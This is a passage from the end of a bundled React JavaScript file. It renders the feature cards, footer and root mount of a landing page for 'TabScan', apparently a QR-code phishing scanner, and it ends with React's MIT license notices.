                      (0, jsx.jsx)("div", { className: "bento-metric", children: "600" }),
                      (0, jsx.jsx)("div", { className: "bento-title", children: "Adaptive Scam Patterns" }),
                      (0, jsx.jsx)("p", { className: "bento-desc", children: "Stores structural URL & QR fingerprints alongside online logistic deltas to catch cloned phishing campaigns automatically." }),
                    ],
                  }),
                  (0, jsx.jsxs)("div", {
                    ref: (el) => { bentoRefs.current[2] = el; },
                    className: "bento-card",
                    children: [
                      (0, jsx.jsx)("div", { className: "bento-metric", children: "<5ms" }),
                      (0, jsx.jsx)("div", { className: "bento-title", children: "Zero-Lag Verification" }),
                      (0, jsx.jsx)("p", { className: "bento-desc", children: "Safe links log silently without popups; Suspicious & Unsafe QR codes raise compact, X-dismissible alerts with one-click Open." }),
                    ],
                  }),
                ],
              }),
            ],
          }),

          (0, jsx.jsxs)("footer", {
            ref: finaleRef,
            className: "finale-card",
            children: [
              (0, jsx.jsx)("span", { className: "scrolly-step-badge", children: "TabScan · v1.4.0" }),
              (0, jsx.jsx)("h2", { children: "Ready to verify your next QR code?" }),
              (0, jsx.jsx)("p", { children: "Jump back to the live camera viewfinder or upload any QR screenshot for an instant Safe, Suspicious, or Unsafe breakdown." }),
              (0, jsx.jsx)("button", {
                type: "button",
                className: "finale-btn",
                onClick: () => window.scrollTo({ top: 0, behavior: "smooth" }),
                children: "Back to Live Scanner ↑",
              }),
            ],
          }),
        ],
      }),
    ],
  });
}

const rootWrapper = Px(La(), 1);
const rootEl = document.getElementById("root");
if (rootEl) {
  (0, bE.createRoot)(rootEl).render((0, rootWrapper.jsx)(pE.default.StrictMode, { children: (0, rootWrapper.jsx)(TabScanCameraScanner, {}) }));
}

/*! Bundled license information:

react/cjs/react.production.js:
  (**
   * @license React
   * react.production.js
   *
   * Copyright (c) Meta Platforms, Inc. and affiliates.
   *
   * This source code is licensed under the MIT license found in the
   * LICENSE file in the root directory of this source tree.
   *)

scheduler/cjs/scheduler.production.js:
  (**
   * @license React
   * scheduler.production.js
   *
   * Copyright (c) Meta Platforms, Inc. and affiliates.
   *
   * This source code is licensed under the MIT license found in the
   * LICENSE file in the root directory of this source tree.
   *)

react-dom/cjs/react-dom.production.js:
  (**
   * @license React
   * react-dom.production.js
   *
   * Copyright (c) Meta Platforms, Inc. and affiliates.
   *
   * This source code is licensed under the MIT license found in the
   * LICENSE file in the root directory of this source tree.
   *)

react-dom/cjs/react-dom-client.production.js:
  (**
   * @license React
   * react-dom-client.production.js
   *
   * Copyright (c) Meta Platforms, Inc. and affiliates.
   *
   * This source code is licensed under the MIT license found in the
   * LICENSE file in the root directory of this source tree.
   *)

react/cjs/react-jsx-runtime.production.js:
  (**
   * @license React
   * react-jsx-runtime.production.js
   *
   * Copyright (c) Meta Platforms, Inc. and affiliates.
   *
   * This source code is licensed under the MIT license found in the
   * LICENSE file in the root directory of this source tree.
   *)
*/
